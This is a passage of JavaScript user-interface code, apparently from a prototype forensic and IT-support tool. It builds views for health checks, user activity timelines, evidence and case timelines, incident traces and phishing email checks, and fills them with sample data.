      tile('IT health check', 'Performance, security, updates and software, hardware and network. Findings with what to do, a timeline, a PDF, and (Advanced) a Fix-it script.', 'health', 'health'),
      tile('Computer usage timeline', 'One user and a period: when the computer was used, programs and websites, what was clicked, an executive summary and a claimed-schedule check.', 'usage', 'usage'),
      tile('Evidence timeline', 'Bring in sign-in logs, phone records, known IPs/numbers and statements (files or screenshots); check them; build one timeline that compares them.', 'evidence', 'evidence'),
      tile('Case timeline (review and publish)', 'One case folder: add evidence and collection runs, let the tool compare them and draft the timeline, then review every row.', 'caseT', 'case', true),
      tile('Incident trace', 'Trace what happened on one computer in a set period: remote-access tools, sign-ins, browser and email traces, deleted files, security software and malware, compared with bank or provider records. Sealed with chain of custody.', 'fraud', 'fraud'),
      tile('Offline examination (disk from another computer)', 'Unlock BitLocker, copy evidence and run the offline health check on a Windows drive that is not running. Booting from this USB opens this automatically.', 'offline', 'offline'),
      tile('Email check', 'Is this email really from who it says? Drop in an .eml or .msg, or paste headers: sender checks, where it started, links unwrapped, green, yellow and red at a glance. Works offline.', 'email', 'email', true)
    ];
    var pendingCount = ROWS.filter(function (r) { return self.needsReview(r.id); }).length;
    var recent = [
      { title: 'Example Bank ACH Matter', sub: 'Case timeline · 129 rows · ' + (pendingCount ? pendingCount + ' need review' : 'all reviewed'), when: 'Today 8:43 PM', dot: dot(pendingCount ? '#ff9500' : '#34c759'), go: function () { self.go('case', { caseTab: 'review' }); } },
      { title: 'Email check · 2026 Base Salary Adjustment', sub: 'Phishing · Microsoft sign-in trap · checked offline', when: 'Today 9:14 AM', dot: dot('#ff3b30'), go: function () { self.eOpen('phish', false); } },
      { title: 'IT health check · WORKSTATION-01', sub: 'Score 74 · 1 act now · 1 fix soon · 1 plan to fix', when: s.ranNow ? 'Today' : 'Nov 21', dot: dot('#34c759'), go: function () { self.go('health', { health: 'results' }); } },
      { title: 'Usage timeline · user2', sub: 'Nov 1 – Nov 12 · executive summary ready', when: 'Nov 12', dot: dot('#34c759'), go: function () { self.go('usage', { uStage: 'results', uTab: 'summary' }); } }
    ];

    // ===== health (prototype: sample data; the app supplies the real check through hcModel())
    var HX = self.hcModel ? self.hcModel() : null, HS = HX && HX.status, HR = HX && HX.result;
    var p = HS ? HS.pct : s.progress;
    var selAreas = HC_CARDS.filter(function (c) { return s.hcAreas[c[0]]; });
    var nA = Math.max(1, selAreas.length);
    var areaIdx = Math.min(nA - 1, Math.floor(p / (100 / nA)));
    var hcCards = HC_CARDS.map(function (c) {
      var on = !!s.hcAreas[c[0]];
      return {
        name: c[1], text: c[2], on: on,
        toggle: function () { var a = copy(s.hcAreas); a[c[0]] = !a[c[0]]; self.setState({ hcAreas: a }); },
        box: 'width: 22px; height: 22px; flex: none; border-radius: 6px; display: flex; align-items: center; justify-content: center; ' + (on ? 'background: #0a6cdb;' : 'border: 2px solid #8e8e93; box-sizing: border-box;'),
        style: 'display: flex; gap: 12px; align-items: flex-start; padding: 16px; border-radius: 14px; text-align: left; ' + (on ? 'border: 2px solid #0a6cdb; background: #e8f1fc;' : 'border: 2px solid #e5e5ea; background: #ffffff;')
      };
    });
    function optRow(o, disabled) {
      return { label: o[1], on: !!s.opt[o[0]] && !disabled, disabled: !!disabled, textStyle: disabled ? 'color: #8e8e93;' : '', toggle: function () { var x = copy(s.opt); x[o[0]] = !x[o[0]]; self.setState({ opt: x }); } };
    }
    var advSys = HC_SYS_OPTS.map(function (o) { return optRow(o, !sysReady); });
    var advWin = HC_WIN_OPTS.map(function (o) { return optRow(o, false); });
    var extras = [];
    if (s.opt.OnlineUpdateSearch) { extras.push('missing-updates search'); }
    if (s.opt.WingetCheck) { extras.push('winget check'); }
    if (s.opt.FixScript) { extras.push('Fix-it script'); }
    if (!s.opt.Autoruns || !sysReady) { extras.push('no Autoruns'); }
    if (!s.opt.QuickNetworkTest) { extras.push('no network test'); }
    var periodText = s.healthDays === 'set' ? (s.hcFrom + ' to ' + s.hcTo) : ('Last ' + s.healthDays + ' days');
    var areas = HS ? HS.areas.map(function (a) { return { name: a.name, status: a.status, dot: dot(a.status === 'Done' ? '#34c759' : a.status === 'Working' ? '#0a6cdb' : a.status === 'Stopped' ? '#ff3b30' : '#c6c6c8') }; }) : selAreas.map(function (c, i) {
      var done = p >= (i + 1) * (100 / nA); var working = !done && i === areaIdx;
      return { name: c[1], status: done ? 'Done' : (working ? 'Working' : 'Waiting'), dot: dot(done ? '#34c759' : (working ? '#0a6cdb' : '#c6c6c8')) };
    });
    var logLines = HS ? HS.log.map(function (l) { return { t: l.t, text: l.text, sub: '', note: l.kind === 'note', problem: l.kind === 'problem' }; }).reverse() : HC_LOG.filter(function (l) { return p >= l.at && (!l.needsSys || (sysReady && s.opt[l.needsSys])); }).map(function (l) { return { t: l.t, text: l.text, sub: l.sub || '', note: !!l.note, problem: false }; }).reverse();
    var notes = logLines.filter(function (l) { return l.note; }).length, problems = logLines.filter(function (l) { return l.problem; }).length;
    var scoreData = HR ? HR.scores : [['Overall', 74], ['Performance', 88], ['Security', 61], ['Updates', 58], ['Hardware', 92], ['Network', 84]];
    var scores = scoreData.map(function (d, i) {
      var c = d[1] >= 80 ? '#34c759' : (d[1] >= 65 ? '#0a6cdb' : '#ff9500');
      return { name: d[0], value: d[1], style: 'display: flex; flex-direction: column; gap: 6px; padding: 16px; border-radius: 18px; background: #ffffff;' + (i === 0 ? ' box-shadow: inset 0 0 0 2px #0a6cdb;' : ''), bar: 'height: 4px; border-radius: 999px; width: ' + d[1] + '%; background: ' + c + ';' };
    });
    var fList = (HR ? HR.findings : FINDINGS).slice().sort(function (a, b) {
      if (s.findTab === 'area') { return a.area === b.area ? PRIORITY[a.p][2] - PRIORITY[b.p][2] : (a.area < b.area ? -1 : 1); }
      return PRIORITY[a.p][2] - PRIORITY[b.p][2];
    });
    var findings = fList.map(function (f) {
      var open = s.findOpen === f.id;
      return { title: f.title, text: f.text, action: s.findTab === 'area' ? f.area : f.action, level: PRIORITY[f.p][0], pill: pill(PRIORITY[f.p][1]), area: f.area, source: f.source, todo: f.todo, open: open, toggle: function () { self.setState({ findOpen: open ? '' : f.id }); } };
    });
    var findTabs = [['priority', 'Fix first'], ['area', 'By area']].map(function (t) { return { label: t[1], on: s.findTab === t[0], style: seg(s.findTab === t[0]), go: function () { self.setState({ findTab: t[0] }); } }; });
    var fixDefs = HR ? (HR.fix ? HR.fix.items.map(function (x, i) { return ['i' + i, x, '']; }) : []) : [['a', 'Windows feature update', 'Microsoft'], ['b', 'Microsoft 365 Apps', 'Microsoft'], ['c', 'Adobe Acrobat Reader', 'winget · Adobe'], ['d', 'SMBv1 off', 'reversible']];
    var fixItems = fixDefs.map(function (x) { return { name: x[1], by: x[2], on: s.fix[x[0]], toggle: function () { var f = copy(s.fix); f[x[0]] = !f[x[0]]; self.setState({ fix: f }); } }; });
    var hasFixit = HR ? !!HR.fix : (s.ranNow ? s.lastHadFix : true);

    // ===== usage (prototype: sample data; the app supplies the real timeline through usModel())
    var UX = self.usModel ? self.usModel() : null, US = UX && UX.status, UR = UX && UX.result;
    var hrsOk = /^(1[0-2]|0?[1-9]):[0-5][0-9] ?(AM|PM)$/i;
    function fmtDate(iso) { var m = /^(\d{4})-(\d{2})-(\d{2})$/.exec(iso || ''); if (!m) { return iso; } var mon = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'][parseInt(m[2], 10) - 1]; return mon + ' ' + parseInt(m[3], 10); }
    var uPeriodText = fmtDate(s.uFrom) + ' – ' + fmtDate(s.uTo) + ', ' + (s.uTo || '').slice(0, 4);
    var uHasSchedule = UR ? UR.claims.length > 0 : !!s.uSchedule;
    var U_D = UR ? UR.days.map(function (d) { return [d.day, d.label, d.work, d.other, d]; }) : U_DAYS;
    var maxDay = Math.max(8, Math.ceil(Math.max.apply(null, U_D.map(function (d) { return d[2] + d[3]; }).concat([0]))));
    var uDays = U_D.map(function (d, i) {
      var on = s.uDay === i;
      return {
        label: d[0] + ' ' + d[1].replace(/^[A-Z][a-z]{2} /, ''), total: (d[2] + d[3]).toFixed(1), on: on, aria: d[0] + ' ' + d[1] + ': ' + (d[2] + d[3]).toFixed(1) + ' hours on screen',
        work: 'width: 100%; border-radius: 0 0 6px 6px; background: #0a6cdb; height: ' + Math.round(d[2] / maxDay * 150) + 'px;',
        other: 'width: 100%; border-radius: 6px 6px 0 0; background: #ff9500; height: ' + Math.round(d[3] / maxDay * 150) + 'px;',
        col: 'flex: 1 0 44px; display: flex; flex-direction: column; justify-content: flex-end; align-items: center; gap: 4px; height: 100%; padding: 6px 4px; border-radius: 10px; border: 0; ' + (on ? 'background: #e8f1fc;' : 'background: transparent;'),
        pick: function () { self.setState({ uDay: i }); }
      };
    });
    var dd = U_D[s.uDay] || U_D[0] || ['', '', 0, 0];
    var uDay = dd[4] ? { title: dd[0] + ' ' + dd[1] + ' · ' + (dd[2] + dd[3]).toFixed(1) + ' hours on screen', text: (dd[4].firstInput ? 'First input ' + dd[4].firstInput + ', last ' + dd[4].lastInput + '. ' : 'No keyboard or mouse use recorded. ') + 'In use ' + dd[4].inUse + ' h' + (dd[4].other ? ', of which ' + dd[4].other + ' h on non-work sites' : '') + '. ' + (dd[4].outside ? 'Use outside work hours: ' + dd[4].outside + ' min. ' : '') + (dd[4].locked ? 'Locked ' + dd[4].locked + ' min. ' : '') + dd[4].pages + ' pages opened.' } : { title: dd[0] + ' ' + dd[1] + ' · ' + (dd[2] + dd[3]).toFixed(1) + ' hours on screen', text: dd[1] === 'Nov 4' ? 'Low computer activity: first input 10:52 AM. Locked 12:10–1:05 PM. Excel and QuickBooks Online on screen 1.4 hours.' : (dd[1] === 'Nov 6' ? 'Use outside work hours: 5:02–6:20 PM (Edge: news and video sites).' : 'Mostly Outlook, Excel, Edge (accounting.example, examplebank.com) and Teams within work hours.') };
    var uStats = (UR ? [[UR.avg + ' h', 'on screen per work day'], [String(UR.outside), 'days with use outside work hours'], [UR.nonWork + '%', 'non-work browsing'], [String(UR.sites), 'websites visited']] : [['5.5 h', 'on screen per work day'], ['3', 'days with use outside work hours'], ['9%', 'non-work browsing'], ['412', 'websites visited']]).map(function (x) { return { n: x[0], label: x[1] }; });
    var uPoints = (UR ? UR.points : [
      ['#0a6cdb', 'Computer activity on work days: about 5.5 hours a day on screen, lowest on Nov 4 (3.1 hours).'],
      ['#ff9500', 'Use outside work hours: 3 days (Nov 3, Nov 6, Nov 10), 2.1 hours in total.'],
      ['#ff9500', 'Some non-work browsing: about 9% of browsing time. Largest categories: News / entertainment, Video / streaming.'],
      ['#8e8e93', 'Personal banking or finance sites (2).'],
      [uHasSchedule ? '#ff9500' : '#8e8e93', uHasSchedule ? 'Less than 25% of on-screen time matched the expected programs or sites for: Nov 4 9:00–11:00 AM "Month-end reconciliation".' : 'No claimed schedule was given.']
    ]).map(function (x) { return { dot: dot(x[0]), text: x[1] }; });
    var uSched = UR ? UR.claims.map(function (c) { return { when: c.when, activity: c.activity, expected: c.expected, match: c.match >= 0 ? c.match + '% ON SCREEN' : 'NO EXPECTED LIST', pill: pill(c.match < 0 ? 'gray' : c.match >= 50 ? 'green' : c.match >= 25 ? 'blue' : 'orange') }; }) : [
      { when: 'Nov 3 · 8:00–10:00 AM', activity: 'Vendor invoices', expected: 'accounting; excel', match: '82% ON SCREEN', pill: pill('green') },
      { when: 'Nov 4 · 9:00–11:00 AM', activity: 'Month-end reconciliation', expected: 'quickbooks; excel', match: '18% ON SCREEN', pill: pill('orange') },
      { when: 'Nov 10 · 1:00–3:00 PM', activity: 'Payroll entry', expected: 'payroll; excel', match: '71% ON SCREEN', pill: pill('green') }
    ];
    var uCats = (UR ? UR.cats : U_CATS).map(function (c, i) { return { name: c[0], pct: c[1] + '%', bar: 'height: 10px; border-radius: 999px; width: ' + c[1] + '%; background: ' + (i === 0 ? '#0a6cdb' : '#ff9500') + ';' }; });
    var uTabs = [['summary', 'Executive summary'], ['days', 'Day by day'], ['sites', 'Websites']].map(function (t) { return { label: t[1], on: s.uTab === t[0], style: seg(s.uTab === t[0]), go: function () { self.setState({ uTab: t[0] }); } }; });
    var uStepIdx = Math.min(U_STEPS.length - 1, Math.floor(s.uProgress / (100 / U_STEPS.length)));
    var uWd = s.uWorkDays || [1, 2, 3, 4, 5], uP = US ? US.pct : s.uProgress;
    var uWeek = ['Sun', 'Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat'].map(function (n, i) { var on = uWd.indexOf(i) >= 0;
      return { name: n, on: on, toggle: function () { var w = uWd.filter(function (x) { return x !== i; }); if (!on) { w.push(i); w.sort(); } self.setState({ uWorkDays: w }); }, style: 'min-height: 36px; min-width: 48px; padding: 0 10px; border-radius: 999px; font-size: 13px; font-weight: 600; ' + (on ? 'border: 0; background: #0a6cdb; color: #ffffff;' : 'border: 1px solid #c6c6c8; background: #ffffff; color: #3c3c43;') }; });

    // ===== evidence (prototype: sample data; the app supplies the real review through evModel())
    var EVX = self.evModel ? self.evModel() : null;
    var evTabs = [['add', '1  Add evidence'], ['check', '2  Check what was read'], ['known', '3  Known numbers and IPs'], ['build', '4  Build the timeline']].map(function (t) { return { label: t[1], on: s.evTab === t[0], style: seg(s.evTab === t[0]), go: function () { self.setState({ evTab: t[0] }); } }; });
    var evFiles = EVX ? EVX.files.map(function (f, i) {
      var isPic = /\.(png|jpe?g|bmp|tiff?|gif|pdf)$/i.test(f.name);
      return { name: f.name, size: f.size, kind: f.kind, tz: f.zone, who: f.person, engine: f.engine, isPic: isPic, notPic: !isPic, ocr: 'Not needed', notStatement: f.kind !== 'Statement',
        setKind: function (e) { self.evSetFile(i, 'kind', e.target.value); }, setTz: function (e) { self.evSetFile(i, 'zone', e.target.value); }, setWho: function (e) { self.evSetFile(i, 'person', e.target.value); }, setEngine: function (e) { self.evSetFile(i, 'engine', e.target.value); },
        remove: function () { self.evRemoveFile(i); } };
    }) : s.evFiles.map(function (f, i) {
      var isPic = /\.(png|jpe?g|bmp|tiff?|gif|pdf)$/i.test(f.name);
      return {
        name: f.name, size: f.size, kind: f.kind, tz: f.tz, who: f.who, ocr: isPic ? 'Tesseract OCR' : 'Not needed', notStatement: f.kind !== EV_KINDS[3], isPic: false, notPic: true, engine: 'Auto', setEngine: function () {},
        setKind: function (e) { self.setEvFile(i, 'kind', e.target.value); }, setTz: function (e) { self.setEvFile(i, 'tz', e.target.value); }, setWho: function (e) { self.setEvFile(i, 'who', e.target.value); },
        remove: function () { var a = s.evFiles.slice(); a.splice(i, 1); self.setState({ evFiles: a, evRead: false }); }
      };
    });
    var timeOk = /^\d{4}-\d{2}-\d{2} \d{2}:\d{2}(:\d{2})?$/;
    var evAll = EV_ROWS.map(function (r) {
      var st = s.evRows[r.id]; var bad = !timeOk.test(st.time); var needs = r.ocr && (!st.checked || bad);
      return { r: r, st: st, bad: bad, needs: needs };
    });
    var evRowsX = EVX ? EVX.rows.filter(function (r) { return !s.evOnlyCheck || r.needs; }).map(function (r) {
      var on = EVX.sel === r.id, bad = EVX.bad.indexOf(r.id) >= 0;
      return { time: r.time, what: r.what, src: r.src, include: r.include, ocr: r.ocr, ocrText: r.needs ? 'READ BY OCR – COMPARE WITH THE PICTURE' : 'READ BY OCR · CHECKED', ocrPill: pill(r.needs ? 'orange' : 'green'),
        err: bad ? 'Time must be a date and time, for example 2026-11-02 16:19:00' : '', check: r.check, hasValue: !!r.valueKey, value: r.value, valueLabel: r.valueLabel,
        timeStyle: 'min-height: 38px; border-radius: 10px; padding: 0 12px; width: 200px; font-variant-numeric: tabular-nums; ' + (bad ? 'border: 2px solid #a11b12;' : 'border: 1px solid #c6c6c8;'),
        style: 'display: flex; gap: 12px; align-items: flex-start; padding: 12px 20px; border-top: 1px solid #e5e5ea; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : '') + (r.include ? '' : ' opacity: 0.55;'),
        pick: function () { self.evPick(r.id); }, toggleInclude: function () { self.evRowSet(r.id, 'Include', r.include ? 'no' : 'yes'); },
        setTime: function (e) { self.evRowSet(r.id, 'Time', e.target.value); }, setWhat: function (e) { self.evRowSet(r.id, r.whatKey, e.target.value); }, setValue: function (e) { self.evRowSet(r.id, r.valueKey, e.target.value); } };
    }) : null;
    var evRows = evRowsX ? evRowsX : s.evRead ? evAll.filter(function (x) { return !s.evOnlyCheck || x.needs; }).map(function (x) {
      var on = s.evSel === x.r.id;
      return {
        time: x.st.time, what: x.st.what, src: x.r.src, include: x.st.include, ocr: x.r.ocr, check: '', hasValue: false, value: '', valueLabel: '', setValue: function () {},
        ocrText: x.needs ? 'READ BY OCR – COMPARE WITH THE PICTURE' : 'READ BY OCR · CHECKED', ocrPill: pill(x.needs ? 'orange' : 'green'),
        err: x.bad ? 'Time must be a date and time, for example 2026-11-02 16:19:00' : '',
        timeStyle: 'min-height: 38px; border-radius: 10px; padding: 0 12px; width: 200px; font-variant-numeric: tabular-nums; ' + (x.bad ? 'border: 2px solid #a11b12;' : 'border: 1px solid #c6c6c8;'),
        style: 'display: flex; gap: 12px; align-items: flex-start; padding: 12px 20px; border-top: 1px solid #e5e5ea; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : '') + (x.st.include ? '' : ' opacity: 0.55;'),
        pick: function () { self.setState({ evSel: x.r.id }); },
        toggleInclude: function () { self.setEvRow(x.r.id, 'include', !x.st.include); },
        setTime: function (e) { self.setEvRow(x.r.id, 'time', e.target.value); },
        setWhat: function (e) { self.setEvRow(x.r.id, 'what', e.target.value); }
      };
    }) : [];
    var evNeeds = evAll.filter(function (x) { return x.needs; }).length;
    var evPicRow = EV_ROWS.filter(function (r) { return r.id === s.evSel; })[0] || EV_ROWS[0];
    var evPic = { title: evPicRow.pic.split(' · ')[0], sub: evPicRow.pic.split(' · ').slice(1).join(' · '), line: s.evRows[evPicRow.id].time + '  ' + EV_ROWS.filter(function (r) { return r.id === evPicRow.id; })[0].what };
    var evIncluded = evAll.filter(function (x) { return x.st.include && !x.bad; });
    var evTimeline = EVX && EVX.result ? EVX.result.rows : evIncluded.slice().sort(function (a, b) { return a.st.time < b.st.time ? -1 : 1; }).map(function (x) {
      var what = x.st.what; s.evKnown.forEach(function (k) { if (k.label) { what = what.split(k.value).join(k.value + ' (' + k.label + ')'); } });
      return { time: x.st.time, src: x.r.src, what: what };
    });
    var evKnownRows = EVX ? EVX.known.map(function (k, i) {
      var f = function (key) { return function (e) { self.evKnownSet(i, key, e.target.value); }; };
      return { value: k.value, type: k.type, label: k.label, trust: k.trust, note: k.note, setValue: f('value'), setType: f('type'), setLabel: f('label'), setTrust: f('trust'), setNote: f('note') };
    }) : s.evKnown.map(function (k, i) {
      return { value: k.value, type: k.type, label: k.label, trust: k.trust, note: k.note, setValue: function () {}, setType: function () {}, setLabel: function (e) { self.setKnown(i, 'label', e.target.value); }, setTrust: function (e) { self.setKnown(i, 'trust', e.target.value); }, setNote: function (e) { self.setKnown(i, 'note', e.target.value); } };
    });

    // ===== case timeline
    var caseTabs = [['evidence', 'Case and evidence'], ['numbers', 'Known numbers and IPs'], ['review', 'Review the timeline'], ['publish', 'Publish']].map(function (t) {
      var label = t[1] + (t[0] === 'review' && pendingCount ? ' · ' + pendingCount : '');
      return { label: label, on: s.caseTab === t[0], style: seg(s.caseTab === t[0]), go: function () { self.setState({ caseTab: t[0] }); } };
    });
    function applyLabels(text) {
      var out = text;
      for (var num in s.labels) { var def = DEFAULT_LABELS[num]; if (s.labels[num] && def && s.labels[num] !== def) { out = out.split(def).join(s.labels[num]); } }
      return out;
    }
    var outCount = ROWS.filter(function (r) { return s.rows[r.id].decision === 'out'; }).length;
    var hlCount = ROWS.filter(function (r) { return r.hl; }).length;
    var filters = [['all', 'All 129'], ['review', 'Needs review ' + pendingCount], ['hl', 'Highlighted ' + (hlCount + 14)], ['out', 'Left out ' + (11 + outCount)]].map(function (f) { return { label: f[1], on: s.filter === f[0], style: chip(s.filter === f[0]), go: function () { self.setState({ filter: f[0] }); } }; });
    var visible = ROWS.filter(function (r) {
      var rs = s.rows[r.id];
      if (s.filter === 'review') { return self.needsReview(r.id); }
      if (s.filter === 'hl') { return !!r.hl; }
      if (s.filter === 'out') { return rs.decision === 'out'; }
      return true;
    });
    function statusInfo(id) {
      var rs = s.rows[id];
      if (rs.decision === 'out') { return { text: 'LEFT OUT', kind: 'gray' }; }
      if (rs.status === 'changed') { return { text: 'CHANGED – REVIEW', kind: 'orange' }; }
      if (rs.status === 'new') { return { text: 'NEW – REVIEW', kind: 'orange' }; }
      if (rs.edit) { return { text: 'EDITED BY YOU', kind: 'blue' }; }
      return { text: 'REVIEWED', kind: 'green' };
    }
    var rowList = visible.map(function (r) {
      var rs = s.rows[r.id]; var on = s.selected === r.id; var si = statusInfo(r.id); var shown = applyLabels(rs.edit || r.draft);
      return {
        t: r.id, time: r.time, record: applyLabels(r.record), preview: shown.length > 120 ? shown.slice(0, 118) + '…' : shown,
        on: on, badge: si.text === 'REVIEWED' ? '' : si.text, badgeStyle: pill(si.kind),
        style: 'width: 100%; display: flex; gap: 12px; align-items: flex-start; padding: 12px 20px; border: 0; border-top: 1px solid #e5e5ea; text-align: left; ' + (on ? 'background: #e8f1fc; box-shadow: inset 3px 0 0 #0a6cdb;' : 'background: transparent;') + (rs.decision === 'out' ? ' opacity: 0.6;' : ''),
        pick: function () { self.selectRow(r.id); }
      };
    });
    var selRow = ROWS.filter(function (r) { return r.id === s.selected; })[0];
    var selSi = statusInfo(selRow.id);
    var sel = { t: selRow.id, day: 'Monday 11/02', time: selRow.time, draft: applyLabels(selRow.draft), statusText: selSi.text, badgeStyle: pill(selSi.kind), records: selRow.records, recCount: selRow.records.length };
    var decision = s.rows[selRow.id].decision;
    var nextId = (function () {
      var ids = ROWS.map(function (r) { return r.id; }); var start = ids.indexOf(s.selected);
      for (var i = 1; i <= ids.length; i++) { var id = ids[(start + i) % ids.length]; if (self.needsReview(id) && id !== s.selected) { return id; } }
      return '';
    })();
    var numbers = [['412-555-0142', 'Phone number · C01'], ['203.0.113.248', 'IP address · B02'], ['203.0.113.30', 'IP address · B02']].map(function (n) {
      return { value: n[0], kind: n[1], trust: n[0] === '203.0.113.30' ? 'Ours' : 'Attacker', setTrust: function () {}, label: s.labels[n[0]], edit: function (e) { var l = copy(s.labels); l[n[0]] = e.target.value; self.setState({ labels: l }); } };
    });
    var sources = [
      ['B01', 'Example Bank emails', 'Statement from the bank · its Written dates become events'],
      ['B02', 'Example Bank sign-in screenshots', 'Read with OCR · every line checked against its picture'],
      ['B03', 'ACH notices', 'Document · amounts and dates'],
      ['C01', 'AT&T call records', 'Phone records · 412-555-0142 labelled'],
      ['S01', 'Account statements', 'Statements'],
      ['Laptop', 'WORKSTATION-01 collection runs', 'Lid, unlock, network joins, sleep, SRUM, browser, RSA app log, remote sessions, Prefetch']
    ].map(function (x) {
      var z = s.srcZones[x[0]]; var has = x[0] !== 'Laptop'; var held = z === 'Not known yet';
      return { id: x[0], name: x[1], sub: x[2] + (has ? '' : ' · Windows logs (UTC), shown in the case zone'), hasZone: has, zone: z || 'Case',
        state: held ? 'HELD – SET THE TIME ZONE' : 'IMPORTED', pill: pill(held ? 'red' : 'green'),
        setZone: function (e) { var zz = copy(s.srcZones); zz[x[0]] = e.target.value; self.setState({ srcZones: zz, toast: x[0] + ': times in the file are ' + e.target.value + (e.target.value === 'Not known yet' ? '. Its records are held out of the comparison until a zone is set.' : '. The file was not changed; its records were re-read and the draft updated.') }); } };
    });
    var keptRows = 129 - outCount;
    var editedCount = ROWS.filter(function (r) { return !!s.rows[r.id].edit; }).length;
    var blocked = pendingCount > 0;
    var pubStats = [[keptRows, 'rows will print', false], [18, 'highlighted', false], [editedCount, 'edited by you', false], [pendingCount, 'still need review', blocked]].map(function (x) { return { n: x[0], label: x[1], numStyle: 'font-size: 26px; font-weight: 700; ' + (x[2] ? 'color: #a11b12;' : '') }; });
    var versionList = s.versions.map(function (v) { return { v: v.v, tag: v.tag, zone: v.zone || 'Eastern', tagStyle: pill(v.tag === 'FINAL' ? 'green' : 'gray'), text: v.text, when: v.when, openLabel: 'Open PDF', open: function () { self.say(OTHER_NOTE + 'published\\' + v.v + '\\timeline.pdf.'); } }; });
    var zOff = ZONE_OFFSET[s.pubZone] || 0;
    var refHour = function (r) { var m = /^(\d{1,2}):(\d{2})/.exec(r.time); var h = m ? parseInt(m[1], 10) : 10; return (h < 8 ? h + 12 : h); };
    var previewRows = ROWS.filter(function (r) { return s.rows[r.id].decision !== 'out'; }).slice(0, 5).map(function (r) {
      var c01 = s.srcZones.C01; var rh = refHour(r);
      var orig = '';
      if (r.id === 'T05' && c01 !== 'Not known yet') { var srcZone = (c01 === 'Case') ? 'Eastern' : c01; if (srcZone !== s.pubZone) { var so = ZONE_OFFSET[srcZone] || 0; var hh = 10 + so; orig = '(' + (srcZone === 'UTC' ? hh + ':03' : ((hh % 12) || 12) + ':03 ' + (hh < 12 ? 'AM' : 'PM')) + ' ' + srcZone + ' as recorded)'; } }
      if (!orig && s.pubZone !== 'Eastern') { orig = '(' + r.time.split('–')[0].replace(/ (AM|PM)$/, '') + (/PM/.test(r.time) ? ' PM' : ' AM') + ' Eastern as recorded)'; }
      return { t: r.id, time: convertClock(r.time, zOff, rh), orig: orig, shows: convertClock(applyLabels(s.rows[r.id].edit || r.draft), zOff, rh) };
    });
    var zp = this.zonePending();
    var heldList = this.heldSources();

    // ===== incident trace
    var fStages = this.fStagesList();
    var totalW = fStages.reduce(function (a, b) { return a + b.w; }, 0);
    var acc = 0; var doneCount = 0; var runName = '';
    var fStageRows = fStages.map(function (st) {
      var start = acc / totalW * 100; acc += st.w; var end = acc / totalW * 100;
      var status = s.fPct >= end ? 'Done' : (s.fPct > start ? 'Running' : 'Waiting');
      if (status === 'Done') { doneCount++; } if (status === 'Running') { runName = st.name; }
      var open = s.fOpenStage === st.name;
      var cat = F_CHECKS.filter(function (c) { return c.id === st.id; })[0];
      return {
        name: st.name, status: status, open: open, dot: dot(status === 'Done' ? '#34c759' : (status === 'Running' ? '#0a6cdb' : '#c6c6c8')),
        detail: (st.detail ? st.detail + ' ' : '') + (cat ? cat.plain + ' ' : '') + (status === 'Done' ? 'Finished. Output and its SHA-256 are listed in the evidence index.' : (status === 'Running' ? 'Working (this stage cannot report its own progress; the bar is estimated from typical time).' : 'Not started yet.')),
        toggle: function () { self.setState({ fOpenStage: open ? '' : st.name }); }
      };
    });
    var fDone = s.fStep === 4 && s.fPct >= 100;
    var simAcc = 0, simTotal = fStages.reduce(function (a, b) { return a + b.w; }, 0);
    var fRun = tcRunView(fStages.map(function (st, i) {
      var start = simAcc / simTotal * 100; simAcc += st.w; var end = simAcc / simTotal * 100;
      var status = s.fPct >= end ? 'Done' : (s.fPct > start ? 'Running' : 'Waiting');
      if (s.fStopped && status === 'Running') { status = 'Failed'; } else if (s.fStopped && status === 'Waiting') { status = 'Skipped'; }
      if (status === 'Done' && st.id === 'SqleParse') { status = 'Partial'; }
      var part = status === 'Running' ? Math.round((s.fPct - start) / Math.max(0.01, end - start) * 100) : null;
      var cat = F_CHECKS.filter(function (c) { return c.id === st.id; })[0];
      return { name: st.name, status: status, percent: part, seconds: status === 'Running' ? st.w * 6 * part / 100 : st.w * 6,
        note: status === 'Running' ? (st.detail || (cat ? cat.plain : 'Working …')) : '', detail: status === 'Partial' ? '16 databases; 2,610 web addresses. One profile\'s history could not be read (path too long) - see sqlecmd\\.' : (status === 'Failed' ? 'Stopped by the examiner at 13:52. What this step had collected is kept.' : (st.detail || (cat ? cat.plain : ''))) };
    }), {
      title: 'Incident trace · ' + (s.fCase || 'test'), sub: 'WORKSTATION-01 · started 1:49 PM · ' + Math.round(s.fPct * 0.47) + ' min elapsed', pct: s.fPct,
      state: s.fStopped ? 'stopped' : (fDone ? 'done' : 'running'), left: fDone ? '' : Math.max(1, Math.round((100 - s.fPct) * 1.6)) + ' min',
      stateText: s.fStopped ? 'Stopped. Everything collected up to then is in the case folder; no master PDF was made.' : (fDone ? 'Finished. The master PDF and the compressed evidence are in the case folder (945 MB packed into 142 MB).' : 'You can close this window; the run keeps going and Reports picks it up again.'),
      log: 'Reading Security-access ...\nReading RDP-sessions ...\nGathering current inventory ...\nV3.5: running add-on collectors (browsers, user registry, network tampering, execution artifacts, IOC sweep) ...',
      open: s.fOpenStage, onToggle: function (n) { self.setState({ fOpenStage: n }); }, listStyle: 'max-height: 420px; overflow-y: auto;'
    });
    var fSteps = F_STEP_NAMES.map(function (n, i) {
      var cur = s.fStep === i; var locked = i === 4 ? s.fMax < 4 : (s.fStep === 4 && !fDone);
      return {
        n: i + 1, label: n, current: cur ? 'step' : 'false', locked: locked,
        go: function () { if (!locked) { self.setState({ fStep: i, fMsg: '' }); } },
        style: 'display: flex; align-items: center; gap: 8px; min-height: 40px; padding: 0 14px 0 6px; border-radius: 999px; font-weight: 600; font-size: 14px; ' + (cur ? 'border: 1px solid #0a6cdb; background: #e8f1fc; color: #0858b3;' : 'border: 1px solid #c6c6c8; background: #ffffff; color: ' + (locked ? '#8e8e93' : '#000000') + ';'),
        num: 'width: 28px; height: 28px; border-radius: 999px; display: flex; align-items: center; justify-content: center; font-size: 13px; ' + (cur ? 'background: #0a6cdb; color: #ffffff;' : 'background: #e3e3e8; color: #000000;')
      };
    });
    var kitOn = F_CHECKS.filter(function (c) { return c.kit && s.fChecks[c.id]; }).length;
    var fChecks = F_CHECKS.map(function (c) {
      var dis = !!c.locked || (c.sys && !sysReady) || (c.needs && !s.fChecks[c.needs]);
      var on = !!s.fChecks[c.id] && !(c.sys && !sysReady) && !(c.needs && !s.fChecks[c.needs]);
